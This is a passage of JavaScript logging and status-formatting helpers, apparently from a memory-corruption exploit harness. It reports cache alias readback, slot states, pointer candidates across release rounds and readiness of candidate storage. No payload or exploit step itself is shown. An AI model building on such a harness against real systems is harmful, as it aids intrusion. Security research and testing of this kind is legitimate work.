 * only the slots that did not. Ten per-slot states are longer than the line needs.
 */
function formatReadbackSlotSummary(slots) {
    if (!slots || slots.length < 2) {
        return "";
    }

    const primed = slots.filter(entry => entry.slot > 0);
    const intact = primed.filter(entry => entry.state === "intact").length;
    const notable = primed.filter(entry => entry.state !== "intact")
        .map(entry => entry.slot + ":" + entry.state);

    return " · slots=" + intact + "/" + primed.length + " intact" +
        (notable.length ? " (" + notable.join(",") + ")" : "");
}

function formatAliasReadbackDetails(aliasReadback, markerOffset) {
    let message = "Cache alias readback=" + aliasReadback.state +
        formatLandingSuffix(aliasReadback, markerOffset);

    if (aliasReadback.readbackHex) {
        message += " · bytes=" + aliasReadback.readbackHex;
    }

    /*
     * The verdict alone cannot tell a copy that never reached the array from one that
     * landed on another descriptor; `miss` carries that split, derived in the oracle.
     */
    if (aliasReadback.miss) {
        message += " · miss=" + aliasReadback.miss;
    }

    message += formatReadbackSlotSummary(aliasReadback.slots);

    if (aliasReadback.detail) {
        message += " · " + aliasReadback.detail;
    }

    return message;
}

function formatMemoryCandidateSummary(release) {
    return release.pointerCandidates.length + " candidates found across " +
        release.releaseRounds + " rounds" +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        " (changed links=" + release.totalChangedLinks + ").";
}

function formatMemorySearchDetails(release) {
    let readError = "none";

    if (release.readError != null) {
        readError = formatCode(release.readError);
    }

    return "Memory search details: rounds=" + release.releaseRounds +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        "; changed links=" + release.totalChangedLinks +
        "; stopped=" + (release.stopReason || "no") +
        "; read error=" + readError + ".";
}

function formatMonitoringRoundSuffix(monitoringRounds) {
    if (!monitoringRounds) {
        return "";
    }

    return " + " + monitoringRounds + " monitor";
}

function getTemporaryHandleForCleanup(handles) {
    if (handles?.preserveTemporaryHandleForCleanup) {
        return 0;
    }

    return handles?.temporaryHandle || 0;
}

function queueVerbosityMessage(runControl, message) {
    runControl.verbosityLogPromise = runControl.verbosityLogPromise
        .then(() => log(message))
        .catch(() => {});
}

function isCandidateStorageSetupUnqualified(candidateSetup) {
    /*
     * In in-wave mode the prime bytes do not exist yet: the read role produces them inside
     * the first copy wave. The open and the control reads are still required, so an empty
     * prime is only acceptable when the candidate read is explicitly pending.
     */
    const primePending = candidateSetup?.candidateReadPending === true;

    return !candidateSetup?.ok || candidateSetup.candidateReady !== true ||
        !candidateSetup.candidateHandle || (!candidateSetup.primeHex && !primePending) ||
        candidateSetup.failureReason;
}
